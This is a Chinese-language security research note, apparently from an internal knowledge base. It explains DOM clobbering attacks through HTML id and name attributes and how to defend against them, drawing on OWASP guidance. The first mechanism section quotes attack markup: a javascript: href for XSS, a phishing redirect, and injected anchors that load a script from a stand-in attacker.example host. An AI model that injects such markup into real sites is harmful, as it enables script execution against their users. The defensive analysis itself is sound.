# r1273A · DOM Clobbering（命名属性遮蔽）：脚本被清洗后仍能把安全标记变成可执行代码（SI · 2026-12-12 实拉，3 独立域一手交叉，3 独点）

> 主题判重：全库 SKILL.md + references + module-memory + co-learn 对 `DOM Clobbering`/`DOM clobber`/`dom clobber` 仅 2 处子串提及（r815A 开放重定向一句「DOM clobbering 一句子串」+ co-learn 一句），0 机制专节；与 §r900A XSS（注入脚本）、§r800C 原型污染（污染原型链）、§r815A 开放重定向（URL 跳转）均异命题。豆包自留地 WB 0 落地，按 rules/07「增＝加厚现有」0 新建。

## 一手来源（3 独立域，均 2026-12-12 实拉）
- OWASP Cheatsheet Series 官方《DOM Clobbering Prevention Cheat Sheet》——WebFetch 200 全文逐字（Introduction/Background/13 条 Guidelines/DOMPurify 与 Sanitizer API 配置/CSP 与 Object.freeze 局限/两则 Example Attack）。第一独立域·官方权威一手。
- 绿盟威胁情报中心《安全敏感变量和内置浏览器 API 克星｜DOM Clobbering 技术防御详解》（ti.nsfocus.com/security-news/IlOap）——WebSearch 逐字（命名空间隔离/MutationObserver 加前缀/五条防御建议）。第二独立域·中文安全厂商一手。
- Monica Lin《An Introduction to DOM Clobbering and Client Side Template Injection (CSTI)》（monicalin.tw/en/blog/2024/security-dom-clobbering-csti）——WebFetch 200 全文逐字（多级 form/iframe clobber、document 内置 API 覆写、DOMPurify 源码、Gmail AMP4Email XSS 真实案例、与原型污染组合）。第三独立域·英文技术博客一手。
- PDF 直链本地回退禁用（CODEBUDDY_WEBFETCH_DISABLE_LOCAL_FALLBACK=1）如实登记，均用 WebFetch 200 正文/WebSearch 逐字。

## 独点1 · 命名属性遮蔽机制：named property visibility 让 id/name 抢在内置 API 与开发者变量之前被解析
- OWASP 逐字定义：「DOM Clobbering is a type of code-reuse, HTML-only injection attack, where attackers confuse a web application by injecting HTML elements whose `id` or `name` attribute matches the name of security-sensitive variables or browser APIs, such as variables used for fetching remote content (e.g., script src), and overshadow their value.」关键点：**HTML-only**（无需注入 `<script>`），把原本安全的标记转成可执行代码；典型用于 HTML sanitizer 已过滤脚本、或脚本执行被严格控制之时。
- 命名属性来源：带 `id`/`name` 的元素会在 `window`/`document` 上生成命名引用，`<form id=x name=x></form>` 使 `document.x === window.x === x === document.getElementById('x')`（OWASP 逐字 true）；**form 的 name 才提供 document 命名访问，单 id 不提供**。
- 优先级机制（named property visibility algorithm）：访问 window/document 属性时，**命名 HTML 元素引用排在内置 API 与开发者已定义属性之前**，故内置 API 也能被遮蔽——`document.cookie` 可被 `<img name=cookie>` 变成元素、`document.getElementById` 被同 id 元素覆盖后调用抛错（Monica Lin 逐字）。
- 三级利用（OWASP 两则 Example Attack 逐字）：① `let redirectTo = window.redirectTo || '/profile/'; location.assign(redirectTo)` → 注入 `<a id=redirectTo href='javascript:alert(1)'>` 得 XSS、或 `href='https://phishing.example/'` 得开放重定向；② `let src = window.config.url || 'script.js'; script.src = src` → 注入 `<a id=config></a><a id=config name=url href='https://attacker.example/payload.js'>` 加载攻击者 JS 得任意客户端代码执行。
- 多级与强转：form 分层 `config.apiUrl.value`；iframe 的 name 可拿到 iframe 内 window 再向下钻（DOM Clobbering strikes back / DOM Clobber3r）；被覆盖变量是 HTMLElement 对象，字符串强转多返回 `[object HTML...]`，需挑 `toString` 有意义的标签——fuzz 得 `HTMLAnchorElement`/`HTMLAreaElement`（其 toString 返回 href，cn-sec 中文逐字）。
- 判据：**凡「用 window/document 属性取 URL/配置再做敏感操作」的代码都是候选点**；清洗脚本不等于清除覆写面。

## 独点2 · 与原型污染/XSS 的分工与组合，以及 CSP/Object.freeze 的能力边界
- DOM Clobbering 与原型污染组合（Monica Lin 逐字）：`<img name=cookie>` 先把 `document.cookie` 覆写成元素，再污染 `Object.prototype.toString = () => 'a=1'`，模板字符串输出该元素时沿原型链调到被污染的 toString，使 `cookie: a=1` 影响后续逻辑——**覆写提供入口，原型污染提供值**，两机制叠加才能改变字符串结果。
- CSP 只缓解部分变体：OWASP 逐字「CSP can only mitigate **some variants** of DOM clobbering attacks, such as when attackers attempt to load new scripts by clobbering script sources, but not when already-present code can be abused for code execution, e.g., clobbering the parameters of code evaluation constructs like `eval()`」。判据：**配了 CSP 不等于 DOM Clobbering 已治理**。
- Object.freeze 局限（OWASP 逐字）：只能作为额外防护且仅用于「application-owned、可信值初始化、留在局部作用域」的配置对象；freeze 是**浅层**，嵌套对象与 getter 返回值仍可变；**不能 freeze `window`/`document`/DOM 元素**——「`window` rejects attempts to prevent extensions, so `Object.freeze(window)` throws」。
- 真实案例（Monica Lin，引自 The Book of Secret Knowledge）：Gmail AMP4Email XSS——AMP validator 严格挡常规 XSS，注入某 HTML 元素后控制台报脚本加载错误、URL 一段为 `undefined`；代码 `if (AMP_MODE.test && window.testLocation) loc = window.testLocation` 被注入元素覆写 `window.testLocation`，拼出攻击者可控脚本 URL。
- 与既有分工：§r900A XSS 管脚本注入，本条管**无脚本的标记覆写**；§r800C 原型污染管原型链，本条管**命名属性命名空间**；§r815A 开放重定向管 URL 参数跳转，本条用覆写 redirectTo 达成同类后果但入口不同；§r796K CSP 是纵深防御一层，不能单独依赖。

## 独点3 · 13 条指南的落地优先级：清洗 → 隔离 → 类型验证 → 局部化
- OWASP 13 条指南：#1 HTML Sanitizers、#2 CSP、#3 Freeze 配置对象、#4 校验所有 DOM 树输入、#5 显式变量声明、#6 不用 document/window 存全局、#7 用前验证 document 内置 API、#8 强制类型检查、#9 strict mode、#10 浏览器特性检测、#11 变量收进局部作用域、#12 生产用唯一变量名、#13 面向对象封装。
- HTML 清洗三法（OWASP #1）：① 完全移除 id/name（有效但影响合法功能）；② **命名空间隔离**——给命名属性值加常量前缀（绿盟中文逐字：markdown 转 HTML 工具给用户标签 id/name 加前缀，可用 MutationObserver 在动态插入前统一加前缀）；③ 动态检测命名属性是否与现有 DOM 树冲突，冲突则移除。
- DOMPurify 配置（OWASP 逐字代码块）：默认 `SANITIZE_DOM` 只清**内置** API/属性的覆写冲突；要防自定义变量须显式开 `var clean = DOMPurify.sanitize(dirty, {SANITIZE_NAMED_PROPS: true});`，把命名属性与 JS 变量用 `user-content-` 前缀隔离。Sanitizer API 默认**不防** DOM clobbering（规格原文 "The Sanitizer API does not protect DOM clobbering attacks in its default state"），须手动 `sanitizerInstance.removeAttribute('id')` / `('name')`；不支持的浏览器回退到 DOMPurify，**不得回退成直接插入未清洗 HTML**。
- 声明与类型（OWASP #5/#7/#8 逐字）：总是用 `var`/`let`/`const` 显式声明；**`let` 不创建 window 属性（不同于 `var`），但 `window.VARNAME` 仍可被覆写**；document 内置属性**即使刚被赋值也会被 DOM Clobbering 遮蔽**（named property visibility）；敏感操作前用 `instanceof` 检查类型——被覆写时值是 `Element` 实例而非预期类型。
- 判据：**单点防御都不完整**——清洗挡注入、命名空间挡自定义变量冲突、类型检查挡已发生的覆写、局部化缩小暴露面；四层叠加才可作为「已治理」。

**不防什么**：不防已被清洗器允许的合法 id/name 参与业务逻辑的滥用；不防服务端鉴权缺失/CSR F 本身；CSP 不挡 eval 参数覆写；Object.freeze 不挡嵌套篡改且不能 freeze window；Sanitizer API 默认态不防；AMP 类强 validator 若把覆写值当可信输入仍中招。
